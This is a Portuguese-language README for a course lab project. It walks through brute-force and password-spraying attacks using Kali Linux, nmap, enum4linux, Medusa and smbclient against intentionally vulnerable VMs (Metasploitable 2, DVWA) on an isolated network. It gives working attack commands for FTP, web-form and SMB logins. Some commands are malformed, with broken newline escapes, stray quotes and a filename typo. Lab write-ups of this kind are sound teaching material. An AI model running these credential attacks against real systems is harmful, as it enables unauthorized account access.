# README-DIO REFERENTE A PROJETO DE CIBERSEGURANÇA A DIO

Este projeto documenta a construção e execução de um laboratório prático de segurança ofensiva e defensiva focado em ataques de força bruta e password spraying utilizando Kali Linux e a ferramenta Medusa contra alvos intencionalmente vulneráveis (Metasploitable 2 e DVWA).

Compreender como ataques de força bruta e password spraying operam em diferentes protocolos e camadas (FTP, HTTP/Web e SMB).
Configurar um laboratório isolado no VirtualBox com duas VMs em rede interna (Host-Only).
Utilizar o medusa, nmap, enum4linux e clientes nativos para auditoria e validação de acesso.

No VirtualBox, acesse Arquivo > Ferramentas > Gerenciador de Rede de Hospedeiro e crie/verifique uma rede Host-Only (ex.: 192.168.44.0/24 com DHCP habilitado ou IPs estáticos).
Nas configurações de Rede da VM Kali Linux e da VM Metasploitable 2:
Adaptador 1: conectado em Placa exclusiva de hospedeiro (Host-Only Adapter).
# para acessar o formulário web do dvwa 
Identifique os IPs atribuídos dentro de cada VM e valide a conectividade e os serviços ativos a partir do Kali:
  # Descobrir IP da interface local
  "ip a"

  # Validar conectividade com o alvo (substitua pelo IP da sua VM Metasploitable 2)
  "ping -c 3 192.168.44.129"

  # Mapear portas e versões dos serviços alvo
  "nmap -sV -sC -p 21,80,139,445 192.168.44.129"

  #criar wordlist  de usuários:
  "echo -e "user/nmsfadmin/nadmin/nroot" > users.txt"

  #criar wordlist de senhas :
  "echo -e "123456/npassword/nqwerty/nmsfadmin" > pass.txt"

   medusa  é uma ferramenta de linha de comando criada para realizar ataques de força bruta
  -h 192.168.44.129 \  ip do alvo(no caso metasploitable 2)
  -U users.txt\
  -P pass.txt \
  -M ftp \
  -http\

  " medusa -h 192.168.44.129 -U users.txt -P pass.txt -M http \
  -m PAGE:'dvwa/login.php'\
  -m FORM:'username^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6"

  por fim achar o usuario e a senha que tiverem [SUCCESS] e acessar o dvwa


  
  #agora para usar password spraying em smb:
  (testa poucas senhas em muitos usuarios)
  
  enum4linux interage com protocolo SMB
  -a ativa tecnicas de enumeração
  192.168.44.129 ip do alvo(no caso metasploitable 2)
  |  pipe redireciona a saída do comando 
  tee exibe o resultado na tela do terminal e salva uma cópia em um arquivo.
  enum4_output.txt arquivo feito para gravar a saida do comando
  
    
  "enum4linux -a 192.168.44.129 | tee enum4_output.txt"
  
  esse comando executa uma varredura de rede no alvo
  
  #Para abri-lo é necessario usar o comando 
    
  "less enum4_output.txt" 
  
  podendo navegar em varios arquivos com nomes reais dos usuarios do sistema para ter uma boa      base para um ataque  com possiveis alvos.
  
  #Criar wordlist de usuarios:
  echo - e "user/nmsfadmin/nservice > smb_users.txt

  #criar wordlist de senhas:
   echo - e "password/n123456/nWelcome123/nmsfadmin" > senhas_spray.txt (SENHAS MAIS VAZADAS)

   #O ataque:
   
   medusa  é uma ferramenta de linha de comando criada para realizar ataques de força bruta
  -h 192.168.44.129 \  ip do alvo(no caso metasploitable 2)
  -U smb_users.txt\
  -P senhas_spray.txt \
  -M smbnt \
  -t 2  dois usuario   \
  -T 50 até 50 hosts em paralelo\

  " medusa -h 192.168.44.129 -U smb_users.txt -P psenhas_spray.txt -M smbnt -t 2 -T 50 \"
  
   encontrar o [ACCOUNT FOUND] com a senha e o usuario

   #Validação do smb:
   smbclient serviço usado para login
   -L login
   192.168.44.129 ip do alvo
   -U msfadmin

   smbclient -L //192.168.44.129 -U msfadmin(usuario encontrado)

   após isso usar a senha para ter o acesso mostrando a conta disponivel
